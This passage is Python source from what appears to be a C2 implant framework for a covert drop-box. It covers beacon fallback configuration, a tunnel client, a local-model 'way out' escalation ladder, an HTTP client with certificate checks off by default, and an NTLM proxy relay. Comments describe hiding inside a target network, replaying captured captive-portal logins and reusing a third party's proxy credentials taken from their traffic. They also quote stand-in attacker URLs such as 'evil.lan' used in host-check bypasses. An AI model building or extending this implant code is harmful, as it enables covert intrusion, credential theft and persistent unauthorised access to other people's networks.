    unknown = [key for key in raw if key not in _WAY_OUT_MODEL_KEYS]
    if unknown:
        raise ValueError(
            "c2.way_out.model has %s, which is not a setting it has: it "
            "takes %s" % (", ".join(repr(key) for key in unknown),
                          ", ".join(_WAY_OUT_MODEL_KEYS)))
    model = dict(_WAY_OUT_MODEL_DEFAULTS)
    enabled = raw.get("enabled", False)
    if not isinstance(enabled, bool):
        raise ValueError(
            "c2.way_out.model.enabled is %r, and only the boolean true "
            "enables it. It ships off, and not out of timidity: without a "
            "device nobody can say what inference costs on PoE, so the first "
            "operator to switch it on is the first measurement" % (enabled,))
    model["enabled"] = enabled
    endpoint = raw.get("endpoint", model["endpoint"])
    if not isinstance(endpoint, str) or not _way_out_is_loopback(endpoint):
        raise ValueError(
            "c2.way_out.model.endpoint is %r, and the model exists for this "
            "implant's own decision: it is reached on loopback only. A "
            "listener an implant can reach across the network is one anybody "
            "on the network the implant is hiding in can reach" % (endpoint,))
    model["endpoint"] = endpoint
    name = raw.get("name", model["name"])
    if not isinstance(name, str):
        raise ValueError("c2.way_out.model.name is %r, which is not a model "
                         "name" % (name,))
    model["name"] = name
    asked_for = raw.get("timeout_seconds")
    model["timeout_seconds"] = _way_out_whole(
        "model.timeout_seconds",
        model["timeout_seconds"] if asked_for is None else asked_for, 1)
    # **And bounded above by the time the publishing cycle has for it.**
    # The scout's cycle is `capture_slice()` then `publish_once()` --
    # which is where the model is asked -- then
    # `sleep(max(1, interval - _CAPTURE_SLICE))`, with `interval` half
    # the freshness window (`scout/scout.py`'s `main`). So the period is
    # `interval + ask`, and the document stays inside its own window
    # only while `ask` leaves the slice's worth of room: at the window's
    # exact half the period equals `document_max_age_seconds` and the
    # first jitter makes every document stale. One capture slice of
    # margin is the smallest honest bound.
    # **And what kind of bound it is.** `timeout_seconds` reaches
    # urllib as a *socket inactivity* deadline, not a bound on the whole
    # question: a model that trickles bytes never trips it. So this
    # ceiling is necessary and not sufficient, and `scout/model.py`
    # measures the wall clock and says so when a cycle is overrun. A
    # refusal on the strength of a bound that does not exist would be
    # this file claiming more than it knows.
    ceiling = max(1, int(document_max_age // 2) - _WAY_OUT_CAPTURE_SLICE)
    if not model["enabled"]:
        # **A deadline for a question nobody asks cannot be a reason to
        # refuse anything.** The shipped `configs/raccoon.yaml` writes
        # `timeout_seconds: 120` *explicitly*, inside a `model:` mapping
        # that ships `enabled: false` -- and so does the copy-paste
        # block on the operator page. So every real deployment was on
        # the refuse path below, not the clamp path the fix was measured
        # against, and `read_way_out_policy` turns that refusal into
        # `_way_out_disabled()`: measured, any
        # `document_max_age_seconds` under 270 switched off all four
        # rungs, the handoff, the trail and the rung-4 poller, over one
        # log line on a device nobody can reach.
        #
        # The previous round's Major was "the operator never wrote the
        # number they were blamed for". They do write it -- because the
        # repository wrote it for them -- and the setting still has no
        # effect while the stage is off. Clamped for tidiness, refused
        # for nothing.
        if model["timeout_seconds"] > ceiling:
            model["timeout_seconds"] = ceiling
        return model
    if ceiling < _WAY_OUT_MODEL_FLOOR:
        # **An enabled model needs a deadline it can answer inside.**
        # Measured on a real `qwen2.5:0.5b` in an arm64 container with
        # the design's own limits: **0.49 s to 3.34 s** per question
        # over twelve asks (the design's `## Measurements`). A ceiling
        # below `_WAY_OUT_MODEL_FLOOR` is a configuration that reports
        # itself working and times out on every cycle -- at
        # `document_max_age_seconds: 30` the clamp produced a **one
        # second** deadline and said so at `INFO`, which is a feature
        # switched off by arithmetic with no operator told.
        #
        # Refused by name, because both numbers are the operator's and
        # either one fixes it.
        raise ValueError(
            "c2.way_out.model is enabled and document_max_age_seconds is "
            "%d, which leaves the question %d second(s) -- the scout "
            "publishes every %d and the capture slice takes %d of that. A "
            "real small model answered in 0.49-3.34 s when this was "
            "measured, so anything under %d is a model that times out on "
            "every cycle: raise document_max_age_seconds, or switch the "
            "model off"
            % (document_max_age, ceiling, int(document_max_age // 2),
               _WAY_OUT_CAPTURE_SLICE, _WAY_OUT_MODEL_FLOOR))
    if asked_for is None:
        # **The default is clamped, not refused.** A `ValueError` here
        # becomes `_way_out_disabled()` in `read_way_out_policy`, so
        # bounding the *default* turned the whole way out off -- all
        # four rungs, the handoff and the trail -- for any
        # `document_max_age_seconds` between 30 and 239 as soon as the
        # file carried any `model` mapping at all, including the
        # shipped spelling `model: {enabled: false}`. Measured. The
        # operator never wrote the number they were blamed for, and the
        # feature that exists for an implant with no channel was the
        # thing switched off. A default that does not fit is a default
        # to lower.
        if model["timeout_seconds"] > ceiling:
            logger.info(
                "c2.way_out.model.timeout_seconds was not set and its "
                "default of %ds does not fit the scout's publishing cycle "
                "(document_max_age_seconds = %d leaves %ds), so it is %ds "
                "here", model["timeout_seconds"], document_max_age,
                ceiling, ceiling)
            model["timeout_seconds"] = ceiling
    elif model["timeout_seconds"] > ceiling:
        raise ValueError(
            "c2.way_out.model.timeout_seconds is %d and the scout's "
            "publishing cycle leaves %d seconds for the question "
            "(document_max_age_seconds = %d, so it publishes every %d and "
            "the capture slice takes %d of that). The model is asked on "
            "the publishing thread, so a longer deadline stops the scout "
            "publishing at all and the beacon's document goes stale with "
            "nothing saying why: lower it, or raise "
            "document_max_age_seconds"
            % (model["timeout_seconds"], ceiling, document_max_age,
               int(document_max_age // 2), _WAY_OUT_CAPTURE_SLICE))
    if model["enabled"] and not model["name"]:
        raise ValueError(
            "c2.way_out.model is enabled and names no model, so the scout "
            "would have nothing to ask: name the model it should pull")
    return model


def _way_out_is_loopback(endpoint: str) -> bool:
    """Whether a URL's host is this host, by text and not by resolution.

    By text on purpose: a name that resolves to 127.0.0.1 today is a name
    somebody else's DNS can move tomorrow, and this check is about where
    the implant's inference is allowed to be -- a question the file has to
    settle, not the network.
    """
    text = (endpoint or "").strip().lower()
    for scheme in ("http://", "https://"):
        if text.startswith(scheme):
            # **The authority ends where `urlsplit` ends it**, which
            # is at `/`, `?` **or** `#`. This read stopped at `/`
            # alone, so `http://evil.lan:11434?@127.0.0.1` had an
            # "authority" of `evil.lan:11434?@127.0.0.1`, whose last
            # `@`-segment is `127.0.0.1` -- and the guard said loopback
            # while urllib sent the request to `evil.lan`. Measured end
            # to end with an off-host listener: the prompt left the
            # device in cleartext and the answer that came back put a
            # `p_success` of 0.99 on **rung 4**, the one irreversible
            # move. `#` is the same hole.
            #
            # And **userinfo is refused rather than stripped**, which is
            # what `_way_out_on_this_network` has always done for rung
            # 2's target and says why: an authority with a `@` in it is
            # a URL somebody is being clever with, no Ollama endpoint
            # carries one, and its presence is the answer. That removes
            # the `rsplit("@")` whose only purpose was to accept
            # `http://evil.com@127.0.0.1/` -- which nobody needs and
            # which is the shape this whole family of tricks is built
            # from. `evidence._netloc` already reads an authority this
            # way, with the same comment.
            host = text[len(scheme):]
            for stop in ("/", "?", "#"):
                host = host.split(stop, 1)[0]
            if "@" in host:
                return False
            if host.startswith("["):
                host = host[1:].split("]", 1)[0]
            else:
                host = host.split(":", 1)[0]
            # **Literals only.** This set held `"localhost"`, and the
            # docstring above gives the reason it must not: "a name
            # that resolves to 127.0.0.1 today is a name somebody
            # else's DNS can move tomorrow". Measured in a container
            # with `172.17.0.3 localhost` in `/etc/hosts` --
            # `gethostbyname("localhost")` answered `172.17.0.3`, the
            # prompt left the host, and a third party answered with a
            # recommendation for rung 4.
            #
            # And `_way_out_on_this_network`, three hundred lines up,
            # already **refuses** `localhost` for rung 2's borrow
            # target with that same reasoning. The two guards disagreed
            # about the same string, in the direction that matters. The
            # shipped endpoint is `http://127.0.0.1:11434`, so this
            # costs nothing.
            return host in ("127.0.0.1", "::1")
    return False


def tunnel_config_from_yaml(c2_cfg: dict, env=None) -> Optional[dict]:
    """Build the endpoint's `tunnel` block from `c2.tunnel`, or None.

    The sibling of `beacon_config_from_fallback` for the other thing a
    drop-box can run, and the reason goal 3 of this work is reachable: on
    a host where systemd starts the endpoint there is no beacon above it
    and no generated config block, so the file has to be able to say the
    same eight things the generator bakes in.

    `c2.tunnel` is **this host as a tunnel client** -- the endpoint dials
    out. `c2.tunnel_server` is the other side, the socket endpoints dial
    in to, and nothing here reads it. The two look alike and mean opposite
    things, exactly as `c2.fallback` and `c2.listeners` do; see
    `listeners/registry.py`.

    No `c2.tunnel` block at all yields None and is not an error: every
    deployment that predates this feature has none, and all of them have
    to keep starting.

    **The PSK is not read from the file.** Under `Noise_NKpsk0` the
    endpoint presents no static key of its own, so the PSK plus the
    server's public key is the entire credential, and this repository
    already settled where such a thing lives when it kept
    `RACCOON_LISTENER_TOKEN` out of the same file: a shared secret does
    not belong in something somebody will paste into a ticket. It comes
    from `RACCOON_TUNNEL_PSK`, which
    `services/raccoon-tunnel.service` supplies through an
    `EnvironmentFile`. A `psk` key found in the file is **refused by
    name**, whether the tunnel is enabled or not: ignoring it silently
    would leave the secret sitting in git with nobody told, and a
    refusal that waited for somebody to switch the tunnel on would have
    chosen the worst possible moment to appear.

    `env` is a seam for the tests. The deployed path is `os.environ`.

    Every problem is a `ValueError` naming the field, including the ones
    `tunnel_config_problem` finds: this is where the config is loaded, so
    this is where that predicate is asked. The caller decides what a
    refusal costs -- `tunnel_standalone` exits, and
    `beacon_config_from_fallback` leaves the block out and logs, because
    the beacon is the access and the tunnel is the convenience.
    """
    tunnel = c2_cfg.get("tunnel") if isinstance(c2_cfg, dict) else None
    if tunnel is None:
        return None
    if not isinstance(tunnel, dict):
        raise ValueError("c2.tunnel is %s, not a mapping"
                         % type(tunnel).__name__)
    if "psk" in tunnel:
        raise ValueError(
            "c2.tunnel.psk is not read from this file: it is the whole "
            "credential, and a shared secret does not belong in something "
            "somebody will paste into a ticket. Delete the key and put the "
            "value in %s instead, the way "
            "services/raccoon-tunnel.service does with an EnvironmentFile."
            % _TUNNEL_PSK_ENV)

    enabled = bool(tunnel.get("enabled"))
    psk = ""
    if enabled:
        source = os.environ if env is None else env
        supplied = source.get(_TUNNEL_PSK_ENV, "")
        problem = None
        try:
            _tunnel_key(supplied, _TUNNEL_PSK_ENV,
                        "this host's pre-shared key")
        except ValueError as exc:
            problem = str(exc)
        if problem:
            # Raised outside the except block, as `_tunnel_key` raises its
            # own: nothing that touched the value may ride along in the
            # exception chain.
            raise ValueError(
                "%s, and c2.tunnel is enabled. It is deliberately not in "
                "the config file; see services/raccoon-tunnel.service"
                % problem)
        psk = supplied.strip()

    # Every field, always, so this and the generator produce one shape.
    # `server`, `port`, `public_key` and `identity` are passed through
    # untouched rather than defaulted, so that a block which cannot work
    # is named by `tunnel_config_problem` below and not quietly completed
    # here into something that dials the wrong place.
    block = {
        "enabled": enabled,
        "server": tunnel.get("server", ""),
        "port": tunnel.get("port"),
        "public_key": tunnel.get("public_key", ""),
        "psk": psk,
        "identity": tunnel.get("identity", ""),
        "keepalive_seconds": tunnel.get("keepalive_seconds",
                                        _DEFAULT_KEEPALIVE),
        "allow_slow_crypto": bool(tunnel.get("allow_slow_crypto")),
    }
    problem = tunnel_config_problem({"c2": {"tunnel": block}})
    if problem:
        raise ValueError(problem)
    return block


def beacon_config_from_fallback(c2_cfg: dict, dropbox: bool = True,
                                env=None) -> dict:
    """Build a Beacon config from a `c2` block of `configs/raccoon.yaml`.

    Reads `c2.fallback.*`, which is the **beacon** side of the file: the
    channels an implant on this host will try. `c2.listeners` is the
    server side and is read by `listeners.registry` instead.

    A transport absent from the file becomes an empty mapping, which the
    beacon reads as disabled. That is why this cannot simply pass the
    fallback block through: the beacon expects its transports at the top
    of its own `c2` block, not nested under `fallback`.

    `c2.tunnel` comes through `tunnel_config_from_yaml` and lands at
    `c2.tunnel` of the config this returns, which is where both `Beacon`
    and `TunnelEndpoint` look for it.

    `c2.egress_decider` comes through `read_egress_policy` and lands at
    `c2.egress_decider` beside it. Neither is a transport, so neither is
    in the loop over `_FALLBACK_TRANSPORTS`. The decider block is **always**
    present in what this returns, unlike the tunnel's: the reader cannot
    fail, so a key that was sometimes absent would only make every later
    reader write `.get("egress_decider") or {}` and get the default wrong
    once. It is read from `c2` and not from `c2.fallback`, because the
    fallback block is the five legs and a policy is not a leg -- and a
    policy found *inside* `c2.fallback` is left unread and said out loud,
    because it is the one unusable policy `read_egress_policy` never sees
    and would otherwise be the only misconfiguration here with no line to
    its name.

    **A tunnel this host cannot run does not cost it its beacon, and does
    not lose its reason either.** That loader refuses a block it cannot
    make, naming the field. Here the block is left out -- it is the only
    one there is, and in the `psk`-in-the-file case it is the one holding
    the file's secret, so handing it on would let `tunnel start` dial
    with the value this rule exists to refuse. What is kept is the
    reason, at `c2.tunnel_problem`, which `Beacon._tunnel_start` answers
    the operator with. Without it `tunnel_mode_problem` would take its
    no-block arm and say "generate the build with the tunnel enabled",
    which is false and unactionable advice for a host whose tunnel came
    from a file.

    The beacon starts either way, because it is the access and the tunnel
    is the convenience. The log line is a second channel and not the only
    one: this function is reached only when Sliver is unavailable and
    `c2.fallback.enabled` is true, and it writes to a rotating file, so a
    refusal that lived only there would be a refusal nobody saw.
    """
    fallback = c2_cfg.get("fallback") or {}
    if not isinstance(fallback, dict):
        # `fallback: true` instead of a block, which reads like a switch
        # and is the shape the block's own `enabled` key invites. The
        # loop below used to reach `.get` on it and raise AttributeError
        # before anything validated it -- and this function is the one
        # place a `c2` block becomes a beacon config, so raising here
        # costs the access on a host nobody can reach. The five
        # transports' own posture therefore applies to the block that
        # holds them: unusable reads as absent, said once, with the
        # value in it.
        logger.warning(
            "c2.fallback is %r, which is not a mapping of the five "
            "transports, so none of them was read and the beacon has no "
            "leg configured from this file. The transports belong under "
            "it as a block, as configs/raccoon.yaml ships them.",
            fallback)
        fallback = {}
    block = {
        "beacon_interval_seconds": c2_cfg.get("beacon_interval_seconds", 300),
        "jitter_percent": c2_cfg.get("jitter_percent", 20),
        "encryption_key": c2_cfg.get("encryption_key", ""),
        "proxy": c2_cfg.get("proxy", {}),
        "dropbox": dropbox,
    }
    for transport in _FALLBACK_TRANSPORTS:
        block[transport] = fallback.get(transport, {})
    # A policy nested one level too deep is the one misconfiguration this
    # reader cannot see: `read_egress_policy` is never handed it, so the
    # decider is off while the file shows a complete, plausible block. It
    # is a likely mistake, too -- the decider is *about* fallback
    # behaviour and `c2.fallback` sits immediately beside it -- and the
    # same error one key wide, `budgte: 3`, is refused by name a few
    # functions above. So this one says so as well. **What is read does
    # not change**: a block in the wrong place stays unread, because
    # taking it from either place would make the file's own structure
    # meaningless. It only stops being silent.
    #
    # `isinstance` and not a bare `in`, because `c2_cfg.get("fallback") or
    # {}` leaves a scalar a scalar and `in` on a string is a substring
    # test -- which would answer "yes" to `fallback: egress_decider` and
    # log about a block nobody wrote. The loop above happens to fail
    # first on such a value today; the guard is what keeps this line
    # right if it ever stops doing so.
    #
    # The second half of the line is the state that actually results,
    # because a warning claiming "the decider is off" on a host with a
    # perfectly good `c2.egress_decider` beside the stray one would be a
    # false statement on the one channel the operator has.
    if isinstance(fallback, dict) and "egress_decider" in fallback:
        logger.warning(
            "c2.fallback.egress_decider is not read: the policy belongs at "
            "c2.egress_decider, beside c2.fallback and not inside it. %s",
            "The block at c2.egress_decider is the one that was read"
            if "egress_decider" in c2_cfg else "The decider is off")
    # And the same for the way out, which is the likelier of the two
    # mistakes: the whole feature is about what to do when every fallback
    # leg is dead, so `c2.fallback` is where a reader expects to write it.
    # Nested there it leaves the beacon, the scout and `main.py`'s rung-4
    # poller all off, with a complete and plausible block in the file and
    # nothing in any log -- which is the one failure of this feature
    # nobody can diagnose from a device they cannot reach.
    if isinstance(fallback, dict) and "way_out" in fallback:
        logger.warning(
            "c2.fallback.way_out is not read: the block belongs at "
            "c2.way_out, beside c2.fallback and not inside it. %s",
            "The block at c2.way_out is the one that was read"
            if "way_out" in c2_cfg else "The way out is off")
    # Not a transport, so not in the loop above. A policy that cannot be
    # used reads as off with its reason logged, and never raises: the
    # beacon is the access, and a refusal that stopped it would have cost
    # that access in order to protect a policy.
    block["egress_decider"] = read_egress_policy(c2_cfg.get("egress_decider"))
    # The same argument as the decider's, for the same reason: the reader
    # cannot fail, so a key that was sometimes absent would only make every
    # later reader write `.get("way_out") or {}` and get the default wrong
    # once.
    block["way_out"] = read_way_out_policy(c2_cfg.get("way_out"))
    try:
        tunnel = tunnel_config_from_yaml(c2_cfg, env=env)
    except ValueError as exc:
        logger.error("c2.tunnel cannot be used and has been left out of "
                     "this config: %s", exc)
        block["tunnel_problem"] = str(exc)
        tunnel = None
    if tunnel is not None:
        block["tunnel"] = tunnel
    return {"c2": block}


# ── Stdlib HTTP client ──

class _HttpSession:
    """Minimal HTTP session using urllib — replaces requests.Session."""

    def __init__(self):
        self.proxies: dict = {}
        self.trust_env: bool = True
        # Headers every request through this session carries. One user so
        # far: the borrow rung's `Proxy-Authorization`, which is here
        # rather than in the proxy URL's userinfo because a URL is what
        # `_system_info` reports to the team server and what `proxyinfo`
        # prints -- so a password in it would be persisted in the server's
        # database and rendered in its panel. A third party's credential,
        # captured from their traffic, must not leave the device.
        self.headers: dict = {}
        # The local address every connection from this session leaves by,
        # or None for the kernel's choice. One user: the way out's radio
        # rung, whose route is selected by an `ip rule from <address>` --
        # a rule that matches only packets whose source *is* that address.
        # Without binding it the rung installed a route nothing could ever
        # select and said it had changed how the implant gets out.
        self.source_address = None
        # Whether this session checks the certificate it is given. False
        # is today's behaviour and the shipped default; `Beacon.verify_ssl`
        # is what sets it, from `c2.fallback.https.verify_ssl`, which until
        # now was assigned and read nowhere -- so the key in the file could
        # not be turned on at all and the payload encryption was the only
        # control left over the internet.
        #
        # An attribute rather than a constructor argument because this
        # class has five call sites and `_bound_session` is the one owner
        # of what a session carries; adding it there reaches all of them.
        self.verify: bool = False
        # The SHA-256 of the one certificate this session will accept, or
        # "" for "any". It is the third choice `verify` alone did not
        # offer: a team server started with a plain `--ssl` carries a
        # self-signed certificate, which no CA signed, so chain
        # verification refuses exactly the deployment that needs it most.
        # The fingerprint is then the whole trust statement -- no CA, no
        # hostname, no expiry -- which is what pinning means.
        self.pin_sha256: str = ""
        self._cookie_jar = urllib.request.HTTPCookieProcessor()

    def _build_opener(self):
        handlers = [self._cookie_jar]
        ssl_ctx = ssl.create_default_context()
        if not self.verify or self.pin_sha256:
            # Both halves, because either alone is a hole: CERT_REQUIRED
            # with `check_hostname` off accepts a certificate that is valid
            # for somebody else's name. `create_default_context` has both
            # on, so verification needs no positive branch -- only this
            # one, and it says what it gives up.
            #
            # **A pin supersedes the chain**, which is the ruling in this
            # line. Naming one certificate is the stronger statement: a
            # chain says "somebody a CA trusts vouched for this name", a
            # pin says "this certificate". Requiring both would make the
            # two settings cancel, because the deployment a pin is for --
            # a team server started with a plain `--ssl` -- carries a
            # self-signed certificate that no chain can accept. So with a
            # pin set, the chain is not asked and the fingerprint decides.
            ssl_ctx.check_hostname = False
            ssl_ctx.verify_mode = ssl.CERT_NONE
            if self.verify and self.pin_sha256:
                logger.debug("https: pin_sha256 is set, so the certificate "
                             "chain is not checked -- the pin is the "
                             "stronger statement")
        keylog = os.environ.get("SSLKEYLOGFILE")
        if keylog and hasattr(ssl_ctx, "keylog_filename"):
            ssl_ctx.keylog_filename = keylog
        if self.source_address:
            # urllib's own handlers pass no `source_address` to
            # `http.client`, so the two below are subclasses that do. See
            # `source_address` above for why this exists at all.
            handlers.append(_SourceBoundHttpsHandler(ssl_ctx,
                                                     self.source_address,
                                                     self.pin_sha256))
            handlers.append(_SourceBoundHttpHandler(self.source_address))
        else:
            handlers.append(_PinnedHttpsHandler(ssl_ctx, self.pin_sha256))

        if self.proxies:
            handlers.append(urllib.request.ProxyHandler(self.proxies))
        elif not self.trust_env:
            handlers.append(urllib.request.ProxyHandler({}))

        return urllib.request.build_opener(*handlers)

    def post(self, url: str, json_data: dict, headers: dict,
             timeout: float = 30) -> "_HttpResponse":
        body = json.dumps(json_data, separators=(",", ":")).encode()
        req = urllib.request.Request(url, data=body, method="POST")
        for k, v in dict(self.headers, **headers).items():
            req.add_header(k, v)
        if "Content-Type" not in headers:
            req.add_header("Content-Type", "application/json")

        opener = self._build_opener()
        try:
            resp = opener.open(req, timeout=timeout)
            return _HttpResponse(resp.getcode(), resp.read())
        except urllib.error.HTTPError as e:
            return _HttpResponse(e.code, e.read() if hasattr(e, "read") else b"")
        except urllib.error.URLError as e:
            if "proxy" in str(e.reason).lower() or "tunnel" in str(e.reason).lower():
                raise _ProxyError(str(e.reason)) from e
            raise

    def post_raw(self, url: str, body: bytes, headers: dict,
                 timeout: float = 30) -> "_HttpResponse":
        """POST bytes as they are, with the content type the caller names.

        `post` above serialises JSON, which is what every leg of this
        beacon sends. The captive-portal rung sends a form body it did not
        compose -- it replays exactly what the scout saw the host send --
        so it needs the bytes passed through unchanged.

        An HTTP error status is an answer and not an exception here, as it
        is in `post`: a portal that refuses is the thing the rung has to
        report.
        """
        req = urllib.request.Request(url, data=body, method="POST")
        for key, value in dict(self.headers, **headers).items():
            req.add_header(key, value)
        opener = self._build_opener()
        try:
            resp = opener.open(req, timeout=timeout)
            return _HttpResponse(resp.getcode(), resp.read())
        except urllib.error.HTTPError as e:
            return _HttpResponse(e.code,
                                 e.read() if hasattr(e, "read") else b"")

    def head(self, url: str, timeout: float = 10) -> "_HttpResponse":
        req = urllib.request.Request(url, method="HEAD")
        opener = self._build_opener()
        try:
            resp = opener.open(req, timeout=timeout)
            return _HttpResponse(resp.getcode(), b"")
        except urllib.error.HTTPError as e:
            return _HttpResponse(e.code, b"")


class _SourceBoundHttpHandler(urllib.request.HTTPHandler):
    """`urllib`'s HTTP handler, with every connection bound to one address.

    `HTTPHandler.http_open` hands `http.client.HTTPConnection` to
    `do_open` and forwards no extra keyword, so there is no way to ask
    `urllib` for a source address. A subclass with a connection factory is
    the whole of it.
    """

    def __init__(self, source_address):
        urllib.request.HTTPHandler.__init__(self)
        self._source_address = source_address

    def http_open(self, req):
        def connection(*args, **kwargs):
            kwargs["source_address"] = self._source_address
            return http_client.HTTPConnection(*args, **kwargs)
        return self.do_open(connection, req)


def read_pin_sha256(raw) -> str:
    """`c2.fallback.https.pin_sha256`, normalised, or "" for absent.

    An operator pastes this out of `openssl x509 -fingerprint -sha256`,
    which prints upper case separated by colons, or out of `sha256sum`,
    which prints lower case with a newline. All three are the same pin, so
    all three are accepted.

    Anything that is not a SHA-256 is **refused**, not ignored: a typo in
    a pin that is silently dropped leaves an operator believing a channel
    is pinned when it is not, which is worse than no pin at all.
    """
    if raw is None:
        return ""
    if not isinstance(raw, str):
        raise ValueError(
            "c2.fallback.https.pin_sha256 is %r, which is not a string. It "
            "is the SHA-256 of the team server's certificate in DER form, "
            "64 hex characters" % (raw,))
    text = raw.strip().replace(":", "").replace(" ", "").lower()
    if not text:
        return ""
    if len(text) != 64 or any(c not in "0123456789abcdef" for c in text):
        raise ValueError(
            "c2.fallback.https.pin_sha256 is %r, which is not a SHA-256: it "
            "has to be 64 hex characters, the digest of the team server's "
            "certificate in DER form. Get it with: openssl x509 -in "
            "cert.pem -outform DER | sha256sum" % (raw,))
    return text


class _PinnedCertificate(ssl.SSLError):
    """The peer presented a certificate that is not the pinned one."""


def _check_pin(sock, pin: str) -> None:
    """Hold a connected TLS socket to `pin`, or close it and raise.

    Read off the socket after the handshake, so what is judged is the
    certificate the peer actually presented and not anything the server
    says about itself. `binary_form=True` because the pin is over DER --
    the form every tool that prints a certificate fingerprint uses, and
    the only one that is unambiguous.
    """
    der = sock.getpeercert(binary_form=True)
    if not der:
        sock.close()
        raise _PinnedCertificate(
            "the peer presented no certificate, and a pin is configured")
    seen = hashlib.sha256(der).hexdigest()
    if not hmac.compare_digest(seen, pin):
        sock.close()
        raise _PinnedCertificate(
            "certificate pin mismatch: the peer presented %s and "
            "c2.fallback.https.pin_sha256 names %s" % (seen, pin))


class _PinnedHttpsConnection(http_client.HTTPSConnection):
    """An HTTPS connection that will not carry a request to a wrong peer.

    The pin is judged in `connect`, before `http.client` writes a byte of
    the request: a mismatch must not leak the envelope to whoever
    answered, and the envelope is the request body.
    """

    pin_sha256 = ""

    def connect(self):
        http_client.HTTPSConnection.connect(self)
        if self.pin_sha256:
            _check_pin(self.sock, self.pin_sha256)


class _PinnedHttpsHandler(urllib.request.HTTPSHandler):
    """`_PinnedHttpsConnection`, optionally bound to a source address.

    One handler rather than two, because the pin and the source bind are
    independent and the combination is reachable: the way out's radio rung
    binds a source, and a pinned beacon that takes that rung must still
    pin.
    """

    def __init__(self, context, pin, source_address=None):
        urllib.request.HTTPSHandler.__init__(self, context=context)
        self._pin = pin
        self._source_address = source_address

    def https_open(self, req):
        pin, source = self._pin, self._source_address

        def connection(*args, **kwargs):
            if source is not None:
                kwargs["source_address"] = source
            conn = _PinnedHttpsConnection(*args, **kwargs)
            conn.pin_sha256 = pin
            return conn
        return self.do_open(connection, req, context=self._context)


class _SourceBoundHttpsHandler(_PinnedHttpsHandler):
    """The same for HTTPS, carrying the session's SSL context with it.

    Kept as a name because the way out's tests and comments refer to it;
    it is `_PinnedHttpsHandler` with no pin.
    """

    def __init__(self, context, source_address, pin=""):
        _PinnedHttpsHandler.__init__(self, context, pin, source_address)


class _HttpResponse:
    def __init__(self, status_code: int, body: bytes):
        self.status_code = status_code
        self._body = body

    def json(self) -> dict:
        return json.loads(self._body)


class _ProxyError(Exception):
    pass


# ── NTLM Proxy Relay ──

class _NtlmProxyRelay:
    """Local CONNECT proxy that handles NTLMv2 auth to an upstream corporate proxy.

    Listens on 127.0.0.1:<random-port>, accepts CONNECT requests from urllib,
    performs the NTLM 3-step handshake on a single TCP connection to the upstream
    proxy, then bridges the raw TCP tunnel bidirectionally.

    This solves the problem where WinINet/urllib cannot do NTLM proxy auth with
    cross-domain credentials (user is not in the proxy's AD domain).
    """

    # Header read guards — a hostile/broken proxy must not be able to make us
    # allocate unbounded memory while parsing the CONNECT response.
    _MAX_LINE = 8192
    _MAX_HEADERS = 100
    # Idle timeout for the handshake only. Cleared before bridging so that a
    # long-lived tunnel is never torn down mid-transfer.
    _HANDSHAKE_TIMEOUT = 30

    def __init__(self, upstream_host: str, upstream_port: int,
                 username: str, password: str, domain: str = "",
                 workstation: str = ""):
        self._upstream = (upstream_host, upstream_port)
        self._user, self._domain = self._split_identity(username, domain)
        self._password = password
        self._workstation = (workstation or platform.node() or "WORKSTATION")
        self._listen_port = 0
        self._server: Optional[socket.socket] = None
        self._thread: Optional[threading.Thread] = None
        self._running = False
        # The local address the hop to the upstream proxy leaves by, or
        # None for the kernel's choice. Set by `Beacon._way_out_bind`
        # while the radio rung holds a lease: see `_connect_upstream`.
        # Not passed to `__init__`, because the relay is started long
        # before any rung runs and the rung has to be able to reach a
        # relay that is already serving.
        self.source_address = None

    @staticmethod
    def _split_identity(username: str, domain: str) -> tuple:
        """Accept 'DOMAIN\\user', 'user@domain' or a separate domain argument."""
        user = username or ""
        if not domain:
            if "\\" in user:
                domain, user = user.split("\\", 1)
            elif "/" in user:
                domain, user = user.split("/", 1)
            elif "@" in user:
                user, domain = user.split("@", 1)
        return user, domain or ""

    @property
    def port(self) -> int:
        return self._listen_port

    @property
    def url(self) -> str:
        return f"http://127.0.0.1:{self._listen_port}"

    @property
    def upstream_url(self) -> str:
        return f"http://{self._upstream[0]}:{self._upstream[1]}"

    @property
    def identity(self) -> str:
        return f"{self._domain}\\{self._user}" if self._domain else self._user

    def start(self) -> int:
        self._server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self._server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self._server.bind(("127.0.0.1", 0))
        self._listen_port = self._server.getsockname()[1]
        self._server.listen(20)
        self._running = True
        self._thread = threading.Thread(
            target=self._accept_loop, daemon=True, name="ntlm-proxy-relay")
        self._thread.start()
        logger.info("NTLM proxy relay on 127.0.0.1:%d -> %s:%d (identity: %s, workstation: %s)",
                    self._listen_port, self._upstream[0], self._upstream[1],
                    self.identity, self._workstation)
        return self._listen_port

    def stop(self):
        self._running = False
        if self._server:
            # close() alone does not wake an accept() blocked in another
            # thread: closing a descriptor someone is blocked on is undefined
            # in POSIX. macOS wakes it anyway (and there shutdown() raises
            # ENOTCONN on a listener, so close() does the waking); Linux
            # leaves the socket bound and still accepting until accept()
            # returns, so a stopped relay would keep an open port on the
            # target. shutdown() is what wakes it there. It can raise --
            # teardown must not, and close() below still runs.
            try:
                self._server.shutdown(socket.SHUT_RDWR)
            except Exception:
                pass
            try:
                self._server.close()
            except Exception:
                pass
            self._server = None
        if self._thread:
            self._thread.join(timeout=2)
            self._thread = None

    def _accept_loop(self):
        while self._running:
            try:
                client, _ = self._server.accept()
            except OSError:
                # Listening socket closed by stop() — normal shutdown.
                break
            except Exception as e:
                logger.debug("NTLM relay accept error: %s", e)
                continue
            try:
                threading.Thread(
                    target=self._handle_client, args=(client,), daemon=True).start()
            except Exception as e:
                logger.debug("NTLM relay spawn error: %s", e)
                try:
                    client.close()
                except Exception:
                    pass

    def _handle_client(self, client: socket.socket):
        upstream = None
        try:
            client.settimeout(self._HANDSHAKE_TIMEOUT)
            request_line = self._read_line(client)
            self._drain_headers(client)

            if not request_line or not request_line.startswith("CONNECT"):
                self._send_error(client, "405 Method Not Allowed")
                return

            parts = request_line.split(" ")
            if len(parts) < 2:
                self._send_error(client, "400 Bad Request")
                return
            target = parts[1]

            upstream = self._connect_upstream()

            # Step 1: CONNECT without auth. Either the proxy lets us straight
            # through, or it answers 407 and offers NTLM.
            self._send_connect(upstream, target, None)
            status, challenge, closed = self._read_response(upstream)

            if status and " 200" in status:
                logger.debug("NTLM relay: upstream needs no auth for %s", target)
                self._establish(client, upstream)
                return

            # Type 1 and Type 3 must travel over the same TCP connection. If the
            # proxy closed it after the 407, open a fresh one.
            if closed:
                upstream.close()
                upstream = self._connect_upstream()

